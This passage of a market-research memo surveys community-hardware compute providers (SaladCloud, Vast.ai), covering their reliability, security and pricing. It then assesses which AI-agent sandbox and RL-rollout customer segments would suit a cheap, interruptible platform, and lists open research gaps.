- **Slower is not the main issue.** One test found 2x differences in per-core speed between hosts, and the cheapest providers had the fastest cores. — [dev.to](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)

#### 3c. Precedents: compute on community or consumer hardware
- **SaladCloud runs containers on gaming PCs.** — [Salad docs, architecture, 13 Jul 2026](https://docs.salad.com/container-engine/explanation/core-concepts/architectural-overview); [Salad FAQ, 8 Dec 2026](https://docs.salad.com/container-engine/explanation/core-concepts/faqs); [Salad security](https://salad.com/security/); [Salad privacy, 29 Sep 2026](https://salad.com/privacy/); [Salad pricing](https://salad.com/pricing/)
  - **How it works.** It installs its own Linux in WSL2 under Hyper-V on Windows. Nodes are in 156 countries, mostly on residential networks with slow uploads.
  - **Reliability.**
    - Nodes are 90–95% reliable, like spot instances.
    - Instances "will be interrupted with no warning".
    - Cold starts take minutes.
    - Over 99% of requests succeed on the first try.
  - **Security.**
    - It uses host-intrusion detection: if a host owner tries to get into the container, "we automatically implode the environment and blacklist the machine".
    - Inbound connections are blocked by default; WireGuard is used for networking.
    - It claims SOC 2 (the security page says Type I).
  - **What fits.** Batch work, inference, fine-tuning and molecular simulation.
  - **What does not fit.** HIPAA workloads; single-instance apps that need high availability; user-interface apps that need consistent sessions; databases.
  - **Its own limit.** "Community Cloud is not intended for data that requires guaranteed physical control of the host."
  - **Price.** CPU-only work runs in the "Lowest (Batch)" tier at $0.005 per vCPU-hour and $0.001 per GB-hour.
- **Vast.ai has three trust tiers for hosts: unverified, verified, and "Secure Cloud".** — [Vast.ai security FAQ](https://docs.vast.ai/guides/reference/faq/security); [Vast.ai machine tiers](https://docs.vast.ai/guides/instances/choosing/find-and-rent); [Vast.ai compliance](https://vast.ai/compliance)
  - "Secure Cloud" hosts are datacenters with Tier 2/3 ratings or ISO 27001.
  - Tenants are isolated from each other only by unprivileged Docker containers. Individual hosts "may have less formal security measures".
  - Its advice: "Don't store credentials in instances", encrypt data, and use Secure Cloud for anything sensitive.
  - HIPAA workloads are allowed only on Secure Cloud.
- **Browser agents need persistent, logged-in sessions and real web identity.**
  - Kernel sells "stay logged in" browsers and "reach sites with identity". — [Kernel](https://www.kernel.sh/blog/series-b-announcement)
  - If the browser does not survive a pause, the agent pays again in tokens to log back in. — [dev.to comment](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)

### Inferences
How well each segment fits a cheap, interruptible platform where the host owner can read workloads (judgement from the findings above):

| Segment | Accepts interruptions or stragglers? | Accepts a host owner who can read the workload? | Fit |
| --- | --- | --- | --- |
| RL rollouts and evals on public tasks (SWE-bench-like, open-source repos, public benchmarks), smaller labs, academics, open-source RL communities | Yes: async RL, retries, dropping failed samples; preemptible tiers exist | Mostly yes for public data | **Best fit**, if the platform can handle bursts (thousands of sandboxes), pre-cache many different images, and pause/resume. Volunteer uplinks and minutes-long cold starts (SaladCloud's experience) are the main weakness. |
| Frontier labs' exclusive or proprietary environments | Somewhat | Probably no: exclusive environments cost 4–5x more, so labs treat them as valuable IP | Poor fit. They buy from Daytona or Modal, or build in-house (DeepSeek). |
| Academic and student research, hobbyists | Yes | Yes for non-sensitive work | Good fit, but these are the classic free-tier abuse population, so card or phone verification is needed. |
| Batch data processing or scraping of public data; CI for open-source projects | Yes | Yes | Good fit for compute. Scraping must not exit from volunteers' home IPs (residential-proxy risk). CI is a mining target (GitHub Actions history). |
| Interactive coding and background agents with private repos and secrets (Cursor- or Cognition-style) | No: users wait and sessions are stateful | No | Poor fit. |
| App builders' preview and hosting environments (Lovable-style) | No: need public URLs and uptime | No | Poor fit, and a phishing magnet. |
| Browser agents | No: logged-in sessions | No; and home IPs are exactly what abusers want | Poor fit, and high abuse risk. |
| Regulated data (HIPAA, finance) | No | No | Excluded. Even SaladCloud and Vast.ai keep these off community hosts. |

- University lab servers, with institutional admins and stable power and network, could form a middle tier like Vast.ai's "verified" hosts. They are more reliable, but they still cannot offer confidentiality from the host's administrator. Pricing them near Daytona's preemptible rate is plausible.

### Gaps
- No public survey asks agent or RL buyers whether they would accept hosts whose owner can read the workload. The segment fits above are inferred from comparable products (SaladCloud, Vast.ai) and RL system design.
- I found no data on whether frontier labs ever run RL environments on non-datacenter or community hardware.
- No published numbers show how much a given interruption rate (for example, 5–10% of nodes lost per hour) slows RL training. SemiAnalysis and DSec describe ways to cope, but no numbers.
- Demand for agent sandboxes in South Asia, or in Pakistan specifically, was not researched.
- How Bolt.new and Replit run their own sandboxes was not researched; Bolt reportedly uses in-browser WebContainers.
